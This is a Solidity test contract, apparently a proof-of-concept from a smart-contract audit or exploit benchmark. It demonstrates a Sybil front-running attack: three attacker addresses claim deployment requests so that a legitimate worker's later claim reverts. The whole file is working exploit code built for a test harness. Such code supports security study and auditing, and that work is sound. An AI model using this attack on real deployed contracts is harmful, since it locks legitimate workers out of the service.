// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L02_r1 is ExhibitHarness {
    address private constant USER = address(0xBEEF);
    address private constant LEGIT_WORKER = address(0xC0FFEE);
    address private constant ATTACKER1 = address(0xA11CE1);
    address private constant ATTACKER2 = address(0xA11CE2);
    address private constant ATTACKER3 = address(0xA11CE3);

    function _createRequest(bytes32 pid) private returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createProjectIDAndDeploymentRequest(
            pid, "base64Proposal", "https://server.example"
        );
    }

    function _claim(bytes32 pid, bytes32 req, address worker) private {
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, req);
    }

    function _claimData(bytes32 pid, bytes32 req) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function _sybilClaimThree() private returns (bytes32 pid, bytes32 req) {
        bytes32 p1 = keccak256(bytes("attack1"));
        _claim(p1, _createRequest(p1), ATTACKER1);

        bytes32 p2 = keccak256(bytes("attack2"));
        _claim(p2, _createRequest(p2), ATTACKER2);

        pid = keccak256(bytes("attack3"));
        req = _createRequest(pid);

        uint256 g = gasleft();
        _claim(pid, req, ATTACKER3);
        _impact("claim_gas", g - gasleft());
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pidBefore = keccak256(bytes("before"));
        bytes32 reqBefore = _createRequest(pidBefore);

        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "legitWorkerClaimsFreshRequest",
            address(blueprint),
            _claimData(pidBefore, reqBefore)
        );
        assertTrue(okBefore, "legitimate claim before attack should succeed");

        (bytes32 pidAfter, bytes32 reqAfter) = _sybilClaimThree();

        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "legitWorkerClaimsFreshRequest",
            address(blueprint),
            _claimData(pidAfter, reqAfter)
        );
        assertFalse(okAfter, "legitimate claim after Sybil capture should revert");
    }
}
